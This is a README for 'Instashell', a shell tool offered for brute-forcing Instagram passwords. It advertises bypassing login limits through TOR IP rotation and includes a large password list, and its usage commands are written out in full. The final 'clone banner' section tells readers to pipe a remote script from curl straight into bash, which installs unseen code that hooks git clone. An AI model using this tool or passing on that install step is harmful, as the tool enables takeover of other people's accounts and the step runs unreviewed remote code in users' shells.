# Live Media Entertainment
### Don't copy this code without give me the credits, nerd! 
Instashell is an Shell Script to perform multi-threaded brute force attack against Instagram, this script can bypass login limiting and it can test infinite number of passwords with a rate of +400 passwords/min using 20 threads.

## Legal disclaimer:
Usage of InstaShell for attacking targets without prior mutual consent is illegal. It's the end user's responsibility to obey all applicable local, state and federal laws. Developers assume no liability and are not responsible for any misuse or damage caused by this program 


### Features
- Multi-thread (400 pass/min, 20 threads)
- Save/Resume sessions
- Anonymous attack through TOR
- Check valid usernames
- Default password list (best +39k 8 letters)
- Check and Install all dependencies

### Usage:
```
git clone https://github.com/LiveMedia48/Instagram-PASS-LOOT/instashell
cd instashell
chmod +x instashell.sh
service tor start
sudo ./instashell.sh
```

### Install requirements (Curl, Tor, Openssl):

```
chmod +x install.sh
sudo ./install.sh
```

### How it works?

Script uses an Android ApkSignature to perform authentication in addition using TOR and rotating the ip address to avoid blocking. 
The script uses Instagram-py algorithm, see the project at: https://github.com/live-media-entertainment/instagram-py

## Live Media clone banner

To show the Live Media banner immediately before Git's normal clone progress when cloning repositories owned by `LiveMedia48`, enable the optional shell integration once:

```bash
bash <(curl -fsSL https://raw.githubusercontent.com/LiveMedia48/LiveMedia48-Template/main/scripts/install-live-media-clone-banner.sh)
```

After installation, use the normal `git clone` command. The banner appears only for `github.com/LiveMedia48/` clone URLs; other Git commands and other owners' repositories are unaffected. This is opt-in because GitHub does not run repository scripts during an ordinary clone.
